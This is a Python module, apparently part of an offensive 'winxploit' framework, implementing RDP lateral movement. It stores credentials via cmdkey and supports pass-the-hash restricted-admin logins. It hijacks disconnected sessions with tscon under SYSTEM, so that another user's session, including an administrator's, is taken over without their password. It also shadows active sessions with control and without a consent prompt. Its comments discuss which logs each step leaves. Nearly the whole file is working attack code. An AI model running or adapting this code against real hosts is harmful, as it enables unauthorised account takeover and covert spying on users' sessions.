"""
winxploit.modules.lateral.rdp - RDP Session Hijacking and Shadowing
=====================================================================

Implements lateral movement via Remote Desktop Protocol (RDP),
supporting three methods:

- **Connect**: Standard RDP connection to the target host.
- **Hijack**: RDP session hijacking via ``tscon.exe`` to take over an
  existing disconnected session (requires SYSTEM privileges).
- **Shadow**: RDP session shadowing to observe or interact with an
  active user session.

**Mechanism**: RDP is the standard Windows remote desktop protocol.
Beyond simple connections, the ``tscon.exe`` utility allows a SYSTEM-
level process to attach any disconnected session to the current
console without requiring the original user's credentials.  Session
shadowing uses the ``mstsc /shadow`` feature or the RDS API.

OPSEC considerations:
    - **MEDIUM**: RDP connections are heavily logged:
      - Security Event ID 4624 (type 10 for RemoteInteractive).
      - TerminalServices-LocalSessionManager events.
      - RDP bitmap cache on the connecting host.
    - Session hijacking via ``tscon.exe`` is less commonly monitored
      but still generates session reconnect events.
    - RDP traffic is encrypted (TLS/NLA).

Prerequisites:
    - For **connect**: Valid credentials and RDP port accessible.
    - For **hijack**: SYSTEM privileges on the target host and a
      disconnected session to hijack.
    - For **shadow**: Remote access and appropriate Group Policy
      settings allowing shadowing.

MITRE ATT&CK:
    - T1021.001 (Remote Services: Remote Desktop Protocol)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import re
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    ModuleResult,
    SessionInfo,
)
from winxploit.utils.locale import is_system_user, sanitize_command_arg

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

_DEFAULT_RDP_PORT = 3389

# Methods supported
_RDP_METHODS = ["connect", "hijack", "shadow"]

# Query sessions command
_QWINSTA_CMD = 'qwinsta /server:{host}'
_QWINSTA_LOCAL = 'qwinsta'

# Session hijack via tscon (requires SYSTEM)
_TSCON_HIJACK = 'tscon {session_id} /dest:console /password:{password}'
_TSCON_HIJACK_NOPWD = 'tscon {session_id} /dest:console'

# Shadow session
_SHADOW_CMD = 'mstsc /shadow:{session_id} /v:{host} /control /noConsentPrompt'

# RDP connection via cmdkey + mstsc
_CMDKEY_ADD = 'cmdkey /generic:"{host}" /user:"{domain}\\{username}" /pass:"{password}"'
_CMDKEY_DELETE = 'cmdkey /delete:"{host}"'
_MSTSC_CONNECT = 'mstsc /v:{host}:{port}'

# Enable RDP via registry (if needed)
_ENABLE_RDP_REG = (
    'reg add "HKLM\\SYSTEM\\CurrentControlSet\\Control\\Terminal Server" '
    '/v fDenyTSConnections /t REG_DWORD /d 0 /f'
)

# Firewall rule for RDP
_ENABLE_RDP_FW = (
    'netsh advfirewall firewall set rule group="Remote Desktop" '
    'new enable=Yes'
)

# NLA (Network Level Authentication) status registry query
_NLA_REG_QUERY = (
    'reg query "HKLM\\SYSTEM\\CurrentControlSet\\Control\\Terminal Server'
    '\\WinStations\\RDP-Tcp" /v UserAuthentication 2>nul'
)

# Regex for robust qwinsta line parsing.
# Matches lines like: " rdp-tcp#0  user1  1  Active"
# or ">console  user2  0  Active"
_QWINSTA_LINE_RE = re.compile(
    r'[> ]*([\w#-]+)\s+(\S+)\s+(\d+)\s+(\w+)'
)


class RDPModule(BaseModule):
    """RDP-based lateral movement with connect, hijack, and shadow support.

    This module provides three RDP-based lateral movement methods:

    **Connect** (default):
        Standard RDP connection to the target host.  Stores credentials
        via ``cmdkey`` and launches ``mstsc.exe``.

    **Hijack**:
        Takes over a disconnected RDP session using ``tscon.exe``.  This
        allows access to another user's session without knowing their
        password, but requires SYSTEM privileges on the target.

    **Shadow**:
        Connects to an active user's session in view/control mode using
        ``mstsc /shadow``.  Requires appropriate Group Policy settings.

    Session hijacking is particularly powerful because it allows an
    attacker with SYSTEM access to take over any disconnected session,
    including those of domain administrators.
    """

    # -- Module metadata ----------------------------------------------------

    name = "lateral/rdp"
    description = (
        "RDP-based lateral movement with session hijacking and shadowing -- "
        "connect, hijack disconnected sessions, or shadow active sessions"
    )
    authors = [
        "@intrusionops (session hijacking research)",
        "Hackchive Labs",
    ]
    references = [
        "https://attack.mitre.org/techniques/T1021/001/",
        "https://medium.com/@intrusionops/session-hijacking-via-tscon-exe-9e0a46e73fc2",
        "https://docs.microsoft.com/en-us/windows-server/administration/windows-commands/tscon",
    ]
    mitre_attack = ["T1021.001"]
    target_os = ["Windows"]
    required_privileges: list[str] = []  # Varies by method
    required_access = RequiredAccess.REMOTE_RDP
    opsec_rating = OpsecRating.MEDIUM
    opsec_artifacts = [
        "RDP connection event (Event ID 4624 type 10)",
        "TerminalServices-LocalSessionManager events",
        "RDP bitmap cache on connecting host",
        "cmdkey credential entry (connect method)",
        "tscon.exe process creation (hijack method)",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = False
    evasion_chain: list[str] = []

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="RHOST",
            description="Target host IP address or hostname",
            option_type=OptionType.ADDRESS,
            required=True,
        )
        self.register_option(
            name="PORT",
            description="RDP port on the target",
            option_type=OptionType.PORT,
            required=True,
            default=_DEFAULT_RDP_PORT,
        )
        self.register_option(
            name="USERNAME",
            description="Username for RDP authentication",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="PASSWORD",
            description="Password for RDP authentication",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="NTLM_HASH",
            description="NTLM hash for restricted admin mode RDP",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="DOMAIN",
            description="Windows domain (use '.' for local authentication)",
            option_type=OptionType.STRING,
            required=False,
            default=".",
        )
        self.register_option(
            name="SESSION_ID",
            description="Session ID to hijack or shadow (for hijack/shadow methods)",
            option_type=OptionType.INTEGER,
            required=False,
        )
        self.register_option(
            name="METHOD",
            description="RDP method: connect, hijack, or shadow",
            option_type=OptionType.ENUM,
            required=True,
            default="connect",
            choices=_RDP_METHODS,
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Verify RDP accessibility and target readiness.

        Probes:
        1. TCP connectivity to the RDP port.
        2. For hijack/shadow: enumerate existing sessions.
        3. Verify credentials or SYSTEM access as needed.
        """
        rhost = self.get_option("RHOST")
        port = self.get_option("PORT")
        method = self.get_option("METHOD")
        session_id = self.get_option("SESSION_ID")

        try:
            # Step 1: Port check
            port_open = await self._check_port(session, rhost, port)
            if not port_open:
                return CheckResult.not_vulnerable(
                    details=f"RDP port {port} is not reachable on {rhost}"
                )

            if method == "connect":
                return await self._check_connect(session, rhost, port)
            elif method == "hijack":
                return await self._check_hijack(session, rhost, session_id)
            elif method == "shadow":
                return await self._check_shadow(session, rhost, session_id)
            else:
                return CheckResult.not_vulnerable(
                    details=f"Unknown method: {method}"
                )

        except Exception as exc:
            return CheckResult.not_vulnerable(details=f"Check failed: {exc}")

    async def run(self, session: Any) -> ModuleResult:
        """Execute the selected RDP method.

        Dispatches to the appropriate handler based on the METHOD option:
        - connect: Standard RDP connection.
        - hijack: Session takeover via tscon.exe.
        - shadow: Session shadowing via mstsc /shadow.
        """
        start_time = datetime.now(UTC)
        method = self.get_option("METHOD")

        try:
            self.ensure_valid()
        except Exception as exc:
            return ModuleResult.failure(error=str(exc))

        if method == "connect":
            result = await self._run_connect(session, start_time)
        elif method == "hijack":
            result = await self._run_hijack(session, start_time)
        elif method == "shadow":
            result = await self._run_shadow(session, start_time)
        else:
            result = ModuleResult.failure(error=f"Unknown method: {method}")

        return result

    # ======================================================================
    # Method implementations
    # ======================================================================

    async def _run_connect(
        self, session: Any, start_time: datetime
    ) -> ModuleResult:
        """Standard RDP connection flow."""
        output_lines: list[str] = []
        artifacts: list[Artifact] = []
        sessions_opened: list[SessionInfo] = []

        output_lines.append("=" * 70)
        output_lines.append("  RDP Connect -- Standard Remote Desktop Connection")
        output_lines.append("=" * 70)
        output_lines.append("")

        rhost = self.get_option("RHOST")
        port = self.get_option("PORT")
        username = self.get_option("USERNAME")
        password = self.get_option("PASSWORD")
        ntlm_hash = self.get_option("NTLM_HASH")
        domain = self.get_option("DOMAIN") or "."

        if not username:
            return ModuleResult.failure(
                error="USERNAME is required for the connect method"
            )

        if not password and not ntlm_hash:
            return ModuleResult.failure(
                error="Either PASSWORD or NTLM_HASH is required for RDP connect"
            )

        # Sanitize password input to prevent command injection
        if password:
            try:
                password = sanitize_command_arg(password)
            except ValueError as exc:
                return ModuleResult.failure(
                    error=f"Password sanitization failed: {exc}"
                )

        try:
            output_lines.append(f"[*] Target: {rhost}:{port}")
            output_lines.append(f"[*] Credentials: {domain}\\{username}")
            output_lines.append("")

            # Verify port
            port_open = await self._check_port(session, rhost, port)
            if not port_open:
                return ModuleResult.failure(
                    error=f"RDP port {port} is not reachable on {rhost}",
                    output="\n".join(output_lines),
                )

            output_lines.append(f"[+] RDP port {port} is accessible")
            output_lines.append("")

            # Check NLA status on target
            nla_status = await self._check_nla(session, rhost)
            if nla_status is not None:
                output_lines.append(
                    f"[*] NLA (Network Level Authentication): "
                    f"{'enabled' if nla_status else 'disabled'}"
                )
                output_lines.append("")

            if password:
                # Store credentials via cmdkey
                # OPSEC: Password is passed via cmdkey /pass: flag.
                # On newer Windows, cmdkey arguments are not visible in
                # process listing, but the credential is stored in
                # Credential Manager and leaves a forensic artifact.
                output_lines.append("[*] Storing credentials via cmdkey ...")
                output_lines.append(
                    "[!] OPSEC: Password passed to cmdkey on command line -- "
                    "visible in process creation events"
                )

                cmdkey_cmd = _CMDKEY_ADD.format(
                    host=rhost, domain=domain,
                    username=username, password=password,
                )
                cmdkey_result = await self._exec(session, cmdkey_cmd)

                if cmdkey_result[2] != 0:
                    output_lines.append(
                        f"[!] cmdkey returned: {cmdkey_result[0].strip()}"
                    )
                else:
                    output_lines.append("[+] Credentials stored")

                artifacts.append(
                    Artifact(
                        artifact_type=ArtifactType.REGISTRY,
                        path=f"cmdkey:{rhost}",
                        action=ArtifactAction.CREATED,
                        cleanup_command=_CMDKEY_DELETE.format(host=rhost),
                        description=(
                            f"Stored credentials for {rhost} via cmdkey"
                        ),
                    )
                )

            # Launch RDP connection
            output_lines.append("[*] Initiating RDP connection ...")

            if ntlm_hash:
                # Restricted admin mode (pass-the-hash RDP)
                mstsc_cmd = (
                    f"mstsc /v:{rhost}:{port} /restrictedAdmin"
                )
                output_lines.append(
                    "[*] Using restricted admin mode (pass-the-hash)"
                )
            else:
                mstsc_cmd = _MSTSC_CONNECT.format(host=rhost, port=port)

            await self._exec(session, f"start /b {mstsc_cmd}")

            output_lines.append(f"[+] RDP connection initiated to {rhost}:{port}")

            sessions_opened.append(
                SessionInfo(
                    session_id=f"rdp_{rhost}_{port}",
                    host=rhost,
                    transport="rdp",
                    user_context=f"{domain}\\{username}",
                    integrity_level="High",
                )
            )

        except Exception as exc:
            return ModuleResult.failure(
                error=f"RDP connect failed: {exc}",
                output="\n".join(output_lines),
            )

        output_lines.append("")
        output_lines.append("=" * 70)
        output_lines.append("  RDP Connect COMPLETE")
        output_lines.append("=" * 70)

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "target": rhost,
                "port": port,
                "method": "connect",
                "username": f"{domain}\\{username}",
            },
            artifacts_created=artifacts,
            sessions_opened=sessions_opened,
            mitre_techniques_used=["T1021.001"],
            start_time=start_time,
            end_time=end_time,
        )

    async def _run_hijack(
        self, session: Any, start_time: datetime
    ) -> ModuleResult:
        """RDP session hijacking via tscon.exe."""
        output_lines: list[str] = []
        artifacts: list[Artifact] = []

        output_lines.append("=" * 70)
        output_lines.append("  RDP Hijack -- Session Takeover via tscon.exe")
        output_lines.append("=" * 70)
        output_lines.append("")

        rhost = self.get_option("RHOST")
        target_session_id = self.get_option("SESSION_ID")

        try:
            # Step 1: Verify SYSTEM context
            output_lines.append("[*] Verifying execution context ...")

            whoami_result = await self._exec(session, "whoami")
            current_user = whoami_result[0].strip()

            if not is_system_user(current_user):
                output_lines.append(
                    f"[!] Current context: {current_user}"
                )
                output_lines.append(
                    "[!] Session hijacking requires SYSTEM privileges"
                )
                output_lines.append(
                    "[*] Use escalation modules to obtain SYSTEM first"
                )
                return ModuleResult.failure(
                    error=(
                        f"SYSTEM privileges required for session hijacking. "
                        f"Current context: {current_user}"
                    ),
                    output="\n".join(output_lines),
                )

            output_lines.append(f"[+] Running as: {current_user}")
            output_lines.append("")

            # Step 2: Enumerate sessions
            output_lines.append("[*] Enumerating sessions ...")

            sessions = await self._enumerate_sessions(session, rhost)

            if not sessions:
                return ModuleResult.failure(
                    error="No sessions found on the target",
                    output="\n".join(output_lines),
                )

            output_lines.append(f"[+] Found {len(sessions)} session(s):")
            for sess in sessions:
                state_marker = " [TARGET]" if (
                    target_session_id and
                    str(sess.get("id", "")) == str(target_session_id)
                ) else ""
                output_lines.append(
                    f"    Session {sess.get('id', '?'):>3}  "
                    f"{sess.get('username', 'N/A'):<25} "
                    f"{sess.get('state', 'N/A'):<15}"
                    f"{state_marker}"
                )
            output_lines.append("")

            # Step 3: Resolve target session
            if not target_session_id:
                # Auto-select first disconnected session
                disconnected = [
                    s for s in sessions
                    if s.get("state", "").lower() == "disc"
                ]
                if not disconnected:
                    return ModuleResult.failure(
                        error="No disconnected sessions found for hijacking",
                        output="\n".join(output_lines),
                    )
                target_session_id = disconnected[0]["id"]
                output_lines.append(
                    f"[*] Auto-selected disconnected session: {target_session_id}"
                )

            # Step 4: Hijack session via tscon
            output_lines.append(
                f"[*] Hijacking session {target_session_id} via tscon.exe ..."
            )

            password = self.get_option("PASSWORD")
            if password:
                tscon_cmd = _TSCON_HIJACK.format(
                    session_id=target_session_id, password=password
                )
            else:
                tscon_cmd = _TSCON_HIJACK_NOPWD.format(
                    session_id=target_session_id
                )

            tscon_result = await self._exec(session, tscon_cmd)

            if tscon_result[2] != 0:
                error_text = tscon_result[1] or tscon_result[0]
                return ModuleResult.failure(
                    error=f"tscon.exe failed: {error_text.strip()}",
                    output="\n".join(output_lines),
                )

            output_lines.append(
                f"[+] Session {target_session_id} hijacked successfully"
            )

            artifacts.append(
                Artifact(
                    artifact_type=ArtifactType.FILE,
                    path=f"Session {target_session_id} hijack on {rhost}",
                    action=ArtifactAction.MODIFIED,
                    description=(
                        f"RDP session {target_session_id} hijacked "
                        f"via tscon.exe on {rhost}"
                    ),
                )
            )

        except Exception as exc:
            return ModuleResult.failure(
                error=f"RDP hijack failed: {exc}",
                output="\n".join(output_lines),
            )

        output_lines.append("")
        output_lines.append("=" * 70)
        output_lines.append("  RDP Hijack COMPLETE")
        output_lines.append("=" * 70)

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "target": rhost,
                "method": "hijack",
                "session_id": target_session_id,
            },
            artifacts_created=artifacts,
            mitre_techniques_used=["T1021.001"],
            start_time=start_time,
            end_time=end_time,
        )

    async def _run_shadow(
        self, session: Any, start_time: datetime
    ) -> ModuleResult:
        """RDP session shadowing via mstsc /shadow."""
        output_lines: list[str] = []
        artifacts: list[Artifact] = []

        output_lines.append("=" * 70)
        output_lines.append("  RDP Shadow -- Session Shadowing")
        output_lines.append("=" * 70)
        output_lines.append("")

        rhost = self.get_option("RHOST")
        target_session_id = self.get_option("SESSION_ID")

        try:
            # Step 1: Enumerate sessions
            output_lines.append("[*] Enumerating sessions ...")

            sessions = await self._enumerate_sessions(session, rhost)

            if not sessions:
                return ModuleResult.failure(
                    error="No sessions found on the target",
                    output="\n".join(output_lines),
                )

            output_lines.append(f"[+] Found {len(sessions)} session(s):")
            for sess in sessions:
                output_lines.append(
                    f"    Session {sess.get('id', '?'):>3}  "
                    f"{sess.get('username', 'N/A'):<25} "
                    f"{sess.get('state', 'N/A'):<15}"
                )
            output_lines.append("")

            # Step 2: Resolve target session
            if not target_session_id:
                active = [
                    s for s in sessions
                    if s.get("state", "").lower() == "active"
                    and s.get("username", "")
                ]
                if not active:
                    return ModuleResult.failure(
                        error="No active sessions found for shadowing",
                        output="\n".join(output_lines),
                    )
                target_session_id = active[0]["id"]
                output_lines.append(
                    f"[*] Auto-selected active session: {target_session_id}"
                )

            # Step 3: Shadow session
            # NOTE: Shadow requires the following Group Policy setting:
            # Computer Configuration > Administrative Templates >
            # Windows Components > Remote Desktop Services >
            # Remote Desktop Session Host > Connections >
            # "Set rules for remote control of Remote Desktop Services
            # user sessions" must be enabled with appropriate permissions.
            output_lines.append(
                f"[*] Shadowing session {target_session_id} ..."
            )
            output_lines.append(
                "[*] Note: Shadow requires Group Policy to allow "
                "remote control of user sessions"
            )

            shadow_cmd = _SHADOW_CMD.format(
                session_id=target_session_id, host=rhost
            )
            await self._exec(session, f"start /b {shadow_cmd}")

            output_lines.append(
                f"[+] Shadow session initiated for session {target_session_id}"
            )

            artifacts.append(
                Artifact(
                    artifact_type=ArtifactType.FILE,
                    path=f"Shadow session {target_session_id} on {rhost}",
                    action=ArtifactAction.CREATED,
                    description=(
                        f"RDP shadow session for session "
                        f"{target_session_id} on {rhost}"
                    ),
                )
            )

        except Exception as exc:
            return ModuleResult.failure(
                error=f"RDP shadow failed: {exc}",
                output="\n".join(output_lines),
            )

        output_lines.append("")
        output_lines.append("=" * 70)
        output_lines.append("  RDP Shadow COMPLETE")
        output_lines.append("=" * 70)

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "target": rhost,
                "method": "shadow",
                "session_id": target_session_id,
            },
            artifacts_created=artifacts,
            mitre_techniques_used=["T1021.001"],
            start_time=start_time,
            end_time=end_time,
        )

    # ======================================================================
    # Check sub-methods
    # ======================================================================

    async def _check_connect(
        self, session: Any, rhost: str, port: int
    ) -> CheckResult:
        """Check readiness for standard RDP connect."""
        username = self.get_option("USERNAME")
        password = self.get_option("PASSWORD")
        ntlm_hash = self.get_option("NTLM_HASH")

        if not username:
            return CheckResult.not_vulnerable(
                details="USERNAME is required for connect method"
            )
        if not password and not ntlm_hash:
            return CheckResult.not_vulnerable(
                details="PASSWORD or NTLM_HASH required for connect method"
            )

        return CheckResult.likely_vulnerable(
            confidence=0.85,
            details=(
                f"RDP port {port} is accessible on {rhost}. "
                f"Credentials provided for {username}. "
                f"Connection can be attempted."
            ),
        )

    async def _check_hijack(
        self, session: Any, rhost: str, target_session_id: int | None
    ) -> CheckResult:
        """Check readiness for session hijacking."""
        # Verify SYSTEM context (locale-aware)
        whoami_result = await self._exec(session, "whoami")
        current_user = whoami_result[0].strip()

        if not is_system_user(current_user):
            return CheckResult.not_vulnerable(
                details=(
                    f"Session hijacking requires SYSTEM. "
                    f"Current context: {current_user}"
                )
            )

        # Enumerate sessions
        sessions = await self._enumerate_sessions(session, rhost)
        disconnected = [
            s for s in sessions
            if s.get("state", "").lower() == "disc"
        ]

        if target_session_id:
            target_found = any(
                str(s.get("id", "")) == str(target_session_id)
                for s in sessions
            )
            if target_found:
                return CheckResult.likely_vulnerable(
                    confidence=0.95,
                    details=(
                        f"Running as SYSTEM. Session {target_session_id} "
                        f"exists and can be hijacked."
                    ),
                )
            return CheckResult.not_vulnerable(
                details=f"Session {target_session_id} not found"
            )

        if disconnected:
            return CheckResult.likely_vulnerable(
                confidence=0.95,
                details=(
                    f"Running as SYSTEM. {len(disconnected)} disconnected "
                    f"session(s) available for hijacking."
                ),
            )

        return CheckResult(
            vulnerable=True,
            confidence=0.5,
            details=(
                "Running as SYSTEM but no disconnected sessions found. "
                "Wait for a user to disconnect or specify a SESSION_ID."
            ),
        )

    async def _check_shadow(
        self, session: Any, rhost: str, target_session_id: int | None
    ) -> CheckResult:
        """Check readiness for session shadowing."""
        sessions = await self._enumerate_sessions(session, rhost)
        active = [
            s for s in sessions
            if s.get("state", "").lower() == "active"
            and s.get("username", "")
        ]

        if target_session_id:
            target_found = any(
                str(s.get("id", "")) == str(target_session_id)
                for s in sessions
            )
            if target_found:
                return CheckResult.likely_vulnerable(
                    confidence=0.8,
                    details=(
                        f"Session {target_session_id} exists. "
                        f"Shadow depends on Group Policy settings."
                    ),
                )
            return CheckResult.not_vulnerable(
                details=f"Session {target_session_id} not found"
            )

        if active:
            return CheckResult.likely_vulnerable(
                confidence=0.7,
                details=(
                    f"{len(active)} active session(s) available for "
                    f"shadowing. Success depends on Group Policy."
                ),
            )

        return CheckResult.not_vulnerable(
            details="No active sessions found for shadowing"
        )

    # ======================================================================
    # Internal helpers
    # ======================================================================

    async def _exec(self, session: Any, command: str) -> tuple[str, str, int]:
        """Execute a command and return ``(stdout, stderr, return_code)``."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)

    async def _check_port(
        self, session: Any, host: str, port: int
    ) -> bool:
        """Test TCP connectivity to host:port."""
        cmd = (
            f'powershell.exe -NoProfile -Command "'
            f"$t = New-Object Net.Sockets.TcpClient; "
            f"try {{ $t.Connect('{host}', {port}); "
            f"Write-Output 'OPEN'; $t.Close() }} "
            f"catch {{ Write-Output 'CLOSED' }}"
            f'"'
        )
        stdout, _, _ = await self._exec(session, cmd)
        return "OPEN" in stdout.upper()

    async def _enumerate_sessions(
        self, session: Any, host: str
    ) -> list[dict[str, Any]]:
        """Enumerate RDP sessions on the target via qwinsta.

        Returns:
            List of dicts with ``id``, ``username``, ``state`` keys.
        """
        sessions: list[dict[str, Any]] = []

        try:
            cmd = _QWINSTA_CMD.format(host=host) if host and host not in ("127.0.0.1", "localhost") else _QWINSTA_LOCAL

            stdout, _, rc = await self._exec(session, cmd)

            if rc != 0 or not stdout:
                return sessions

            for line in stdout.splitlines()[1:]:  # Skip header
                line = line.strip()
                if not line:
                    continue

                # qwinsta output format varies but typically:
                # SESSIONNAME  USERNAME  ID  STATE  TYPE  DEVICE
                parts = line.split()
                if len(parts) >= 3:
                    # Try to parse session info
                    sess_info = self._parse_qwinsta_line(line)
                    if sess_info:
                        sessions.append(sess_info)

        except Exception:
            pass

        return sessions

    @staticmethod
    def _parse_qwinsta_line(line: str) -> dict[str, Any] | None:
        """Parse a single qwinsta output line into a session dict.

        Uses regex for robust parsing across different qwinsta output
        formats and locales.

        Returns:
            dict with ``id``, ``username``, ``state``, ``session_name``
            keys, or None if parsing fails.
        """
        # qwinsta output is column-based. Common patterns:
        # >console  Administrator  1  Active
        #  rdp-tcp#0  user1  2  Active
        #  rdp-tcp  3  Listen
        #  2  Disc

        # Try the regex pattern first for robust matching
        m = _QWINSTA_LINE_RE.match(line)
        if m:
            return {
                "session_name": m.group(1),
                "username": m.group(2),
                "id": int(m.group(3)),
                "state": m.group(4),
            }

        # Fallback: handle lines without a username (e.g., "rdp-tcp  3  Listen")
        line_clean = line.lstrip("> ")
        parts = line_clean.split()
        if not parts:
            return None

        try:
            for i, part in enumerate(parts):
                if part.isdigit():
                    session_id = int(part)
                    # If digit is at position 0 or 1 with no username
                    username = ""
                    if i > 0 and not parts[i - 1].isdigit():
                        # Check if previous part looks like a session name
                        # (contains letters) vs a username
                        if i > 1:
                            username = parts[i - 1]
                    state = parts[i + 1] if i + 1 < len(parts) else "Unknown"
                    session_name = parts[0] if i > 0 else ""

                    return {
                        "id": session_id,
                        "username": username,
                        "state": state,
                        "session_name": session_name,
                    }
        except (ValueError, IndexError):
            pass

        return None

    async def _check_nla(
        self, session: Any, host: str
    ) -> bool | None:
        """Check NLA (Network Level Authentication) status on the target.

        Returns:
            ``True`` if NLA is enabled, ``False`` if disabled,
            ``None`` if the check failed.
        """
        try:
            stdout, _, rc = await self._exec(session, _NLA_REG_QUERY)
            if rc != 0 or not stdout:
                return None
            # UserAuthentication = 1 means NLA is enabled
            if "0x1" in stdout:
                return True
            if "0x0" in stdout:
                return False
            return None
        except Exception:
            return None
